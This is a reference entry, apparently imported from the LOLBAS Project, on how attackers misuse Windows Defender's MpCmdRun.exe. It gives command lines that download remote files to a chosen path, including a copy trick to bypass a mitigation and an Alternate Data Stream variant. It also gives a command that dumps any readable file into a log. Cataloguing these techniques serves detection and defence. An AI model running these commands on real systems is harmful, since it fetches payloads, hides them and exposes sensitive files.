---
title: "MpCmdRun.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, ads, copy, download]
---
# MpCmdRun.exe

Binary part of Windows Defender. Used to manage settings in Windows Defender

## How attackers use it
- **Download** (T1105): Download file to specified path - Slashes work as well as dashes (/DownloadFile, /url, /path)
  `MpCmdRun.exe -DownloadFile -url {REMOTEURL:.exe} -path {PATH_ABSOLUTE:.exe}`
- **Download** (T1105): Download file to specified path. Slashes work as well as dashes (/DownloadFile, /url, /path). Updated version to bypass Windows 10 mitigation.
  `copy "C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.2008.9-0\MpCmdRun.exe" C:\Users\Public\Downloads\MP.exe && chdir "C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.2008.9-0\" && "C:\Users\Public\Downloads\MP.exe" -DownloadFile -url {REMOTEURL:.exe} -path C:\Users\Public\Downloads\evil.exe`
- **ADS** (T1564.004): Download file to machine and store it in Alternate Data Stream
  `MpCmdRun.exe -DownloadFile -url {REMOTEURL:.exe} -path {PATH_ABSOLUTE:.exe}:evil.exe`
- **Copy** (T1552.001): Reads any user-accessible file and dumps its full contents to `%TEMP%\MpCmdRun.log` (UTF-16LE). The file is passed to an internal XML parser which fails for non-XML input, but the raw file content is written to the log before the error.
  `MpCmdRun.exe -DeviceControl -TestPolicyXml {PATH_ABSOLUTE} -Rules`

## Normal locations
- `C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.2008.4-0\MpCmdRun.exe`
- `C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.2008.7-0\MpCmdRun.exe`
- `C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.2008.9-0\MpCmdRun.exe`
- `C:\Program Files\Windows Defender\MpCmdRun.exe`
- `C:\Program Files (x86)\Windows Defender\MpCmdRun.exe`
- `C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.23110.3-0\X86\MpCmdRun.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
